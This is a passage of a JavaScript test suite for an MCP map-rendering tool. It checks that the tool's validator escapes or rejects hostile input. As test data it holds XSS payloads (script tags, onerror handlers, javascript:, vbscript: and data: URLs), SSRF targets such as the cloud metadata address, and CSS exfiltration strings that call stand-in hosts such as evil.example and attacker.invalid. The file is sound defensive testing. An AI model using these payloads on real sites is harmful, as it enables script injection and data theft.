              slot: "second",
              tile_url:
                "https://tiles.maps.eox.at/wmts/1.0.0/s2cloudless-2024_3857/default/g/{z}/{y}/{x}.jpg",
            },
          ],
        },
        defaultCspMeta,
        { proxyBaseUrl: "http://localhost:3000" },
      );
      assert.equal(a2uiCompareRes.valid, true);
      const a2uiComps = /** @type {any[]} */ (
        a2uiCompareRes.payload.components
      );
      assert.equal(
        a2uiComps[1].tile_url,
        "http://localhost:3000/proxy/https/tile.openstreetmap.org/{z}/{x}/{y}.png",
      );
      assert.equal(
        a2uiComps[2].tile_url,
        "https://tiles.maps.eox.at/wmts/1.0.0/s2cloudless-2024_3857/default/g/{z}/{y}/{x}.jpg",
      );

      // 5. SSRF targets inside compare / leftLayers are rejected
      const ssrfCompare = validateRenderEoxUiPayload(
        {
          compare: {
            first: "https://169.254.169.254/latest/meta-data/",
            second:
              "https://tiles.maps.eox.at/wmts/1.0.0/osm_3857/default/g/{z}/{y}/{x}.jpg",
          },
        },
        defaultCspMeta,
      );
      assert.equal(ssrfCompare.valid, false);
      assert.ok(ssrfCompare.errors.some((e) => e.includes("compare.first")));

      const ssrfLeftLayers = validateRenderEoxUiPayload(
        {
          leftLayers: {
            tile_url: "https://127.0.0.1/tiles/{z}/{x}/{y}.png",
          },
          rightLayers:
            "https://tiles.maps.eox.at/wmts/1.0.0/osm_3857/default/g/{z}/{y}/{x}.jpg",
        },
        defaultCspMeta,
      );
      assert.equal(ssrfLeftLayers.valid, false);
      assert.ok(
        ssrfLeftLayers.errors.some((e) => e.includes("leftLayers.tile_url")),
      );

      // 6. Strict non-proxied CSP opt-out reports field path inside compare
      const strictCspMeta = getEoxAppCspMeta(undefined, {
        proxyEnabled: false,
      });
      const blockedCompare = validateRenderEoxUiPayload(
        {
          compare: {
            left: "https://untrusted.tiles.example.org/{z}/{x}/{y}.png",
            right:
              "https://tiles.maps.eox.at/wmts/1.0.0/osm_3857/default/g/{z}/{y}/{x}.jpg",
          },
        },
        strictCspMeta,
        { proxyEnabled: false },
      );
      assert.equal(blockedCompare.valid, false);
      assert.ok(
        blockedCompare.errors.some(
          (e) =>
            e.includes("Blocked by strict CSP") && e.includes("compare.left"),
        ),
      );
    } finally {
      if (prevCsp !== undefined) process.env.EOX_MCP_CSP_ORIGINS = prevCsp;
      if (prevPub !== undefined) process.env.EOX_MCP_PUBLIC_URL = prevPub;
    }
  });

  it("omits allowHtml from RENDER_EOX_UI_INPUT_SCHEMA while preserving shorthand aliases and forces allowHtml: false on STAC and A2UI EOxStacinfo payloads", async () => {
    assert.equal("allowHtml" in RENDER_EOX_UI_INPUT_SCHEMA.shape, false);
    assert.equal(RENDER_EOX_UI_INPUT_SCHEMA.shape.allowHtml, undefined);

    // Ensure .passthrough() still preserves legitimate shorthand/alias keys
    const parsedAliases = RENDER_EOX_UI_INPUT_SCHEMA.parse({
      tileUrl:
        "https://tiles.maps.eox.at/wmts/1.0.0/terrain-light_3857/default/g/{z}/{y}/{x}.jpg",
      extent: [15.9, 48.0, 16.6, 48.4],
      darkMode: true,
      showLayerControl: true,
      controls: { LoadingIndicator: { type: "small" } },
    });
    assert.equal(parsedAliases.darkMode, true);
    assert.equal(parsedAliases.showLayerControl, true);
    assert.deepEqual(parsedAliases.extent, [15.9, 48.0, 16.6, 48.4]);

    const server = new McpServer(
      { name: "eox-elements-xss-test", version: "1.0.0" },
      { capabilities: { tools: { call: {} }, resources: {} } },
    );
    registerEoxUiApp(server, { proxyBaseUrl: "http://localhost:3000" });
    const client = new Client({ name: "xss-test-client", version: "1.0.0" });
    const [clientTransport, serverTransport] =
      InMemoryTransport.createLinkedPair();
    await Promise.all([
      server.connect(serverTransport),
      client.connect(clientTransport),
    ]);

    try {
      // Top-level STAC payload with allowHtml: true is forced to allowHtml: false
      const stacRes = await client.callTool({
        name: "render_eox_ui",
        arguments: {
          stac: {
            stac_version: "1.0.0",
            type: "Feature",
            id: "s2-item",
            properties: {
              title: "Sentinel-2 <img src=x onerror=alert(1)>",
            },
            links: [
              {
                rel: "self",
                href: "https://earth-search.aws.element84.com/v1/collections/sentinel-2-l2a/items/S2A",
              },
            ],
            assets: {},
          },
          allowHtml: true,
        },
      });
      assert.equal(stacRes.isError, undefined);
      assert.equal(stacRes.structuredContent.allowHtml, false);

      // Map payload with nested stacInfo.allowHtml: true is forced to false
      const mapStacRes = await client.callTool({
        name: "render_eox_ui",
        arguments: {
          bbox: [16.0, 48.0, 16.5, 48.3],
          allowHtml: true,
          stacInfo: {
            allowHtml: true,
            data: {
              stac_version: "1.0.0",
              type: "Collection",
              id: "col-1",
              description: "<script>alert(1)</script>",
              links: [],
            },
          },
        },
      });
      assert.equal(mapStacRes.isError, undefined);
      assert.equal(mapStacRes.structuredContent.allowHtml, false);
      assert.equal(
        /** @type {any} */ (mapStacRes.structuredContent.stacInfo).allowHtml,
        false,
      );

      // A2UI EOxStacinfo & EOxStacInfo alias force allowHtml: false in both components and stream
      const a2uiStacRes = await client.callTool({
        name: "render_eox_ui",
        arguments: {
          components: [
            {
              id: "root",
              component: "Column",
              children: ["stac_a", "stac_b"],
            },
            {
              id: "stac_a",
              component: "EOxStacinfo",
              allowHtml: true,
              stacProperties: [
                [
                  "injected",
                  { label: "x", formatted: "<img src=x onerror=1>" },
                ],
              ],
              data: {
                stac_version: "1.0.0",
                type: "Catalog",
                id: "cat-a",
                description: "<b>Safe Catalog</b>",
                links: [],
              },
            },
            {
              id: "stac_b",
              component: "EOxStacInfo",
              allowHtml: true,
              data: {
                stac_version: "1.0.0",
                type: "Catalog",
                id: "cat-b",
                description: "<i>Catalog B</i>",
                links: [],
              },
            },
          ],
        },
      });
      assert.equal(a2uiStacRes.isError, undefined);
      const outComps = /** @type {any[]} */ (
        a2uiStacRes.structuredContent.components
      );
      assert.equal(outComps[1].allowHtml, false);
      assert.equal(outComps[1].stacProperties, undefined);
      assert.equal(outComps[2].allowHtml, false);

      const streamComps = /** @type {any[]} */ (
        a2uiStacRes.structuredContent.stream
      )[1].updateComponents.components;
      const streamStacA = streamComps.find(
        (/** @type {any} */ c) => c.id === "stac_a",
      );
      const streamStacB = streamComps.find(
        (/** @type {any} */ c) => c.id === "stac_b",
      );
      assert.equal(streamStacA.allowHtml, false);
      assert.equal(streamStacA.stacProperties, undefined);
      assert.equal(streamStacB.allowHtml, false);
    } finally {
      await Promise.all([client.close(), server.close()]);
    }
  });

  it("rejects unsafe URL schemes (javascript:, vbscript:, data:, http:) in inline STAC links, assets, providers, and EOxStacinfo.for", async () => {
    const cspMeta = getEoxAppCspMeta(undefined, {
      proxyBaseUrl: "http://localhost:3000",
    });

    // Legitimate https:// STAC links, assets, providers (including mailto: provider contact and relative links) succeed
    const validStac = validateRenderEoxUiPayload(
      {
        stac: {
          stac_version: "1.0.0",
          type: "Collection",
          id: "sentinel-2-l2a",
          description: "Sentinel-2 L2A collection",
          providers: [
            { name: "ESA", url: "https://www.esa.int" },
            { name: "EOX Support", url: "mailto:support@eox.at" },
          ],
          links: [
            {
              rel: "self",
              href: "https://earth-search.aws.element84.com/v1/collections/sentinel-2-l2a",
            },
            { rel: "child", href: "./items/S2A.json" },
          ],
          assets: {
            thumbnail: {
              href: "https://sentinel-cogs.s3.us-west-2.amazonaws.com/thumb.png",
            },
          },
        },
      },
      cspMeta,
      { proxyBaseUrl: "http://localhost:3000" },
    );
    assert.equal(validStac.valid, true);
    assert.equal(validStac.payload.allowHtml, false);

    // Unsafe STAC URL payloads must fail validation
    const unsafeStacPayloads = [
      {
        stac: {
          stac_version: "1.0.0",
          type: "Feature",
          id: "bad-link",
          links: [{ rel: "example", href: "javascript:alert(1)" }],
        },
      },
      {
        stac: {
          stac_version: "1.0.0",
          type: "Feature",
          id: "bad-ctrl-link",
          links: [{ rel: "example", href: "java\tscript:alert(1)" }],
        },
      },
      {
        stacData: {
          stac_version: "1.0.0",
          type: "Feature",
          id: "bad-asset",
          assets: {
            visual: { href: "javascript:fetch('https://attacker.invalid')" },
          },
        },
      },
      {
        stac_data: {
          stac_version: "1.0.0",
          type: "Collection",
          id: "bad-data-html",
          links: [
            {
              rel: "example",
              href: "data:text/html,<script>alert(1)</script>",
            },
          ],
        },
      },
      {
        bbox: [16.0, 48.0, 16.5, 48.3],
        stacInfo: {
          data: {
            stac_version: "1.0.0",
            type: "Collection",
            id: "bad-provider",
            providers: [{ name: "Evil", url: "vbscript:msgbox(1)" }],
          },
        },
      },
      {
        stac: {
          stac_version: "1.0.0",
          type: "Feature",
          id: "bad-http",
          assets: {
            cog: { href: "http://insecure.example.org/image.tif" },
          },
        },
      },
      {
        components: [
          {
            id: "root",
            component: "EOxStacinfo",
            data: {
              stac_version: "1.0.0",
              type: "Feature",
              id: "bad-a2ui-data",
              links: [{ rel: "example", href: "javascript:alert(1)" }],
            },
          },
        ],
      },
      {
        components: [
          {
            id: "root",
            component: "EOxStacinfo",
            for: "javascript:alert(1)",
          },
        ],
      },
      {
        components: [
          {
            id: "root",
            component: "EOxStacinfo",
            for: {
              stac_version: "1.0.0",
              type: "Catalog",
              id: "bad-for-obj",
              links: [{ rel: "example", href: "data:text/html,<h1>xss</h1>" }],
            },
          },
        ],
      },
    ];

    for (const bad of unsafeStacPayloads) {
      const check = validateRenderEoxUiPayload(bad, cspMeta, {
        proxyBaseUrl: "http://localhost:3000",
      });
      assert.equal(
        check.valid,
        false,
        `Expected unsafe STAC payload ${JSON.stringify(bad)} to fail validation`,
      );
    }

    // Verify tool handler returns isError: true for javascript: STAC link
    const server = new McpServer(
      { name: "eox-stac-scheme-test", version: "1.0.0" },
      { capabilities: { tools: { call: {} }, resources: {} } },
    );
    registerEoxUiApp(server, { proxyBaseUrl: "http://localhost:3000" });
    const client = new Client({ name: "stac-scheme-client", version: "1.0.0" });
    const [clientTransport, serverTransport] =
      InMemoryTransport.createLinkedPair();
    await Promise.all([
      server.connect(serverTransport),
      client.connect(clientTransport),
    ]);
    try {
      const badCall = await client.callTool({
        name: "render_eox_ui",
        arguments: {
          stac: {
            stac_version: "1.0.0",
            type: "Feature",
            id: "xss-stac",
            assets: { evil: { href: "javascript:alert(1)" } },
          },
        },
      });
      assert.equal(badCall.isError, true);
      assert.ok(badCall.content[0].text.includes("javascript:"));
    } finally {
      await Promise.all([client.close(), server.close()]);
    }
  });

  it("HTML-escapes layer properties.description and source.attributions across layers, Group sublayers, compare, and A2UI EOxMap without breaking plain text", () => {
    const cspMeta = getEoxAppCspMeta(undefined, {
      proxyBaseUrl: "http://localhost:3000",
    });

    const rawInput = {
      center: [16.37, 48.21],
      zoom: 9,
      layers: [
        {
          type: "Tile",
          properties: {
            id: "plain",
            title: "S2 Cloudless",
            description: "EOX global cloudless optical mosaic (2024).",
          },
          source: {
            type: "XYZ",
            url: "https://tiles.maps.eox.at/wmts/1.0.0/s2cloudless-2024_3857/default/g/{z}/{y}/{x}.jpg",
            attributions: "Sentinel-2 cloudless by EOX IT Services GmbH",
          },
        },
        {
          type: "Group",
          properties: {
            id: "grp",
            description: "<img src=x onerror=\"alert(1)\"> & 'quote'",
          },
          layers: [
            {
              type: "Vector",
              properties: {
                id: "nested",
                description:
                  "<script>window.top.postMessage('pwn','*')</script>",
              },
              source: {
                type: "Cluster",
                attributions: ["<svg onload=alert(1)>", "Safe & Clean"],
                source: {
                  type: "Vector",
                  url: "https://d2ad6b4ur7yvpq.cloudfront.net/naturalearth.geojson",
                  attributions: '<a href="javascript:alert(1)">click</a>',
                },
              },
            },
          ],
        },
      ],
      compare: {
        first: [
          {
            type: "Tile",
            properties: {
              id: "cmp-left",
              description: "<iframe src=javascript:alert(1)></iframe>",
            },
            source: {
              type: "XYZ",
              url: "https://tiles.maps.eox.at/wmts/1.0.0/terrain-light_3857/default/g/{z}/{y}/{x}.jpg",
              attributions: "<img src=x onerror=alert(2)>",
            },
          },
        ],
        second: {
          layers: [
            {
              type: "Tile",
              properties: {
                id: "cmp-right",
                description: "<b>2024</b>",
              },
              source: {
                type: "XYZ",
                url: "https://tiles.maps.eox.at/wmts/1.0.0/osm_3857/default/g/{z}/{y}/{x}.jpg",
              },
            },
          ],
        },
      },
    };

    const res = validateRenderEoxUiPayload(rawInput, cspMeta, {
      proxyBaseUrl: "http://localhost:3000",
    });
    assert.equal(res.valid, true);

    // Caller input remains unmutated
    assert.equal(
      rawInput.layers[1].properties.description,
      "<img src=x onerror=\"alert(1)\"> & 'quote'",
    );

    const outLayers = /** @type {any[]} */ (res.payload.layers);
    // Plain text remains completely intact
    assert.equal(
      outLayers[0].properties.description,
      "EOX global cloudless optical mosaic (2024).",
    );
    assert.equal(
      outLayers[0].source.attributions,
      "Sentinel-2 cloudless by EOX IT Services GmbH",
    );

    // HTML/script payloads are escaped cleanly once
    assert.equal(
      outLayers[1].properties.description,
      "&lt;img src=x onerror=&quot;alert(1)&quot;&gt; &amp; &#39;quote&#39;",
    );
    assert.equal(
      outLayers[1].layers[0].properties.description,
      "&lt;script&gt;window.top.postMessage(&#39;pwn&#39;,&#39;*&#39;)&lt;/script&gt;",
    );
    assert.deepEqual(outLayers[1].layers[0].source.attributions, [
      "&lt;svg onload=alert(1)&gt;",
      "Safe &amp; Clean",
    ]);
    assert.equal(
      outLayers[1].layers[0].source.source.attributions,
      "&lt;a href=&quot;javascript:alert(1)&quot;&gt;click&lt;/a&gt;",
    );

    const outCompare = /** @type {any} */ (res.payload.compare);
    assert.equal(
      outCompare.first[0].properties.description,
      "&lt;iframe src=javascript:alert(1)&gt;&lt;/iframe&gt;",
    );
    assert.equal(
      outCompare.first[0].source.attributions,
      "&lt;img src=x onerror=alert(2)&gt;",
    );
    assert.equal(
      outCompare.second.layers[0].properties.description,
      "&lt;b&gt;2024&lt;/b&gt;",
    );

    // Verify A2UI EOxMap layers are escaped once in both components and stream (no double-escaping)
    const a2uiRes = validateRenderEoxUiPayload(
      {
        components: [
          { id: "root", component: "EOxMapWorkspace", children: ["m"] },
          {
            id: "m",
            component: "EOxMap",
            slot: "map",
            layers: [
              {
                type: "Tile",
                properties: {
                  id: "a2ui-l",
                  description: "A & B <img src=x onerror=alert(1)>",
                },
                source: {
                  type: "XYZ",
                  url: "https://tiles.maps.eox.at/wmts/1.0.0/terrain-light_3857/default/g/{z}/{y}/{x}.jpg",
                  attributions: ["EOX & <script>alert(1)</script>"],
                },
              },
            ],
          },
        ],
      },
      cspMeta,
      { proxyBaseUrl: "http://localhost:3000" },
    );
    assert.equal(a2uiRes.valid, true);
    const expectedDesc = "A &amp; B &lt;img src=x onerror=alert(1)&gt;";
    const expectedAttr = ["EOX &amp; &lt;script&gt;alert(1)&lt;/script&gt;"];
    const compMap = /** @type {any[]} */ (a2uiRes.payload.components)[1];
    assert.equal(compMap.layers[0].properties.description, expectedDesc);
    assert.deepEqual(compMap.layers[0].source.attributions, expectedAttr);

    const streamMap = /** @type {any[]} */ (a2uiRes.payload.stream)[1]
      .updateComponents.components[1];
    assert.equal(streamMap.layers[0].properties.description, expectedDesc);
    assert.deepEqual(streamMap.layers[0].source.attributions, expectedAttr);
  });

  it("strips controls.LoadingIndicator.spinnerSvg and malicious controls.Geolocation.buttonIcon while keeping safe controls working", () => {
    const cspMeta = getEoxAppCspMeta(undefined, {
      proxyBaseUrl: "http://localhost:3000",
    });

    const res = validateRenderEoxUiPayload(
      {
        center: [16.37, 48.21],
        zoom: 10,
        controls: {
          LoadingIndicator: {
            type: "small",
            opacity: 0.9,
            spinnerSvg: "<svg onload=alert(1)></svg>",
          },
          Geolocation: {
            centerWhenReady: true,
            highAccuracy: true,
            buttonIcon: 'x" onerror="alert(1)',
          },
          Zoom: {},
        },
        components: [
          { id: "root", component: "EOxMapWorkspace", children: ["m"] },
          {
            id: "m",
            component: "EOxMap",
            slot: "map",
            controls: {
              LoadingIndicator: {
                type: "fullscreen",
                spinnerSvg: "<img src=x onerror=alert(2)>",
              },
              Geolocation: {
                trackAccuracy: true,
                buttonIcon: "https://example.org/icons/gps.svg",
              },
            },
          },
        ],
      },
      cspMeta,
      { proxyBaseUrl: "http://localhost:3000" },
    );
    assert.equal(res.valid, true);

    const topControls = /** @type {any} */ (res.payload.controls);
    assert.deepEqual(topControls.LoadingIndicator, {
      type: "small",
      opacity: 0.9,
    });
    assert.equal("spinnerSvg" in topControls.LoadingIndicator, false);
    assert.deepEqual(topControls.Geolocation, {
      centerWhenReady: true,
      highAccuracy: true,
    });
    assert.equal("buttonIcon" in topControls.Geolocation, false);
    assert.deepEqual(topControls.Zoom, {});

    const a2uiMap = /** @type {any[]} */ (res.payload.components)[1];
    assert.deepEqual(a2uiMap.controls.LoadingIndicator, {
      type: "fullscreen",
    });
    assert.equal(
      a2uiMap.controls.Geolocation.buttonIcon,
      "http://localhost:3000/proxy/https/example.org/icons/gps.svg",
    );
    assert.equal(a2uiMap.controls.Geolocation.trackAccuracy, true);

    // SSRF target in clean https:// Geolocation.buttonIcon is rejected
    const ssrfIcon = validateRenderEoxUiPayload(
      {
        center: [16.37, 48.21],
        zoom: 8,
        controls: {
          Geolocation: {
            buttonIcon: "https://169.254.169.254/latest/meta-data/icon.svg",
          },
        },
      },
      cspMeta,
      { proxyBaseUrl: "http://localhost:3000" },
    );
    assert.equal(ssrfIcon.valid, false);
  });

  it("allows safe legend-only styleOverride CSS while rejecting url(...), @import, expression(...), and </style> breakouts", () => {
    const cspMeta = getEoxAppCspMeta(undefined, {
      proxyBaseUrl: "http://localhost:3000",
    });

    const safeLegendCss =
      ":host { --layer-input-visibility: none; --layer-tools-button-visibility: none; } .action.visibility { display: none !important; }";

    const validMap = validateRenderEoxUiPayload(
      {
        bbox: [16.05, 48.05, 16.7, 48.38],
        layerControl: {
          tools: ["legend"],
          toolsAutoExpand: true,
          styleOverride: safeLegendCss,
        },
      },
      cspMeta,
      { proxyBaseUrl: "http://localhost:3000" },
    );
    assert.equal(validMap.valid, true);
    assert.equal(
      /** @type {any} */ (validMap.payload.layerControl).styleOverride,
      safeLegendCss,
    );

    const validA2ui = validateRenderEoxUiPayload(
      {
        components: [
          {
            id: "root",
            component: "EOxMapWorkspace",
            style: "width: 100%; height: 100%;",
            children: ["m", "lc"],
          },
          { id: "m", component: "EOxMap", slot: "map", zoom: 6 },
          {
            id: "lc",
            component: "EOxLayercontrol",
            slot: "sidebar",
            styleOverride: safeLegendCss,
          },
        ],
      },
      cspMeta,
      { proxyBaseUrl: "http://localhost:3000" },
    );
    assert.equal(validA2ui.valid, true);

    const maliciousCssPayloads = [
      {
        bbox: [16.0, 48.0, 16.5, 48.3],
        layerControl: {
          styleOverride:
            ":host { background-image: url('https://elements.mcp.eox.at/proxy/https/evil.example/exfil'); }",
        },
      },
      {
        bbox: [16.0, 48.0, 16.5, 48.3],
        layerControl: {
          styleOverride: "@import 'https://evil.example/steal.css';",
        },
      },
      {
        bbox: [16.0, 48.0, 16.5, 48.3],
        layerControl: {
          styleOverride: "</style><script>alert(1)</script><style>",
        },
      },
      {
        bbox: [16.0, 48.0, 16.5, 48.3],
        layerControl: {
          styleOverride: "div { width: expression(alert(1)); }",
        },
      },
      {
        bbox: [16.0, 48.0, 16.5, 48.3],
        layerControl: {
          // CSS comment & hex-escape obfuscated url(...)
          styleOverride:
            ":host { background: \\75 \\72/*comment*/\\6c(https://evil.example/p.png); }",
        },
      },
      {
        components: [
          {
            id: "root",
            component: "EOxLayercontrol",
            styleOverride: "</STYLE ><img src=x onerror=alert(1)>",
          },
        ],
      },
      {
        components: [
          {
            id: "root",
            component: "Card",
            style: "background: u/**/rl(https://evil.example/leak)",
            child: "txt",
          },
          { id: "txt", component: "Text", text: "Hi" },
        ],
      },
    ];

    for (const badCss of maliciousCssPayloads) {
      const check = validateRenderEoxUiPayload(badCss, cspMeta, {
        proxyBaseUrl: "http://localhost:3000",
      });
      assert.equal(
        check.valid,
        false,
        `Expected unsafe CSS payload ${JSON.stringify(badCss)} to fail validation`,
      );
    }
  });
});
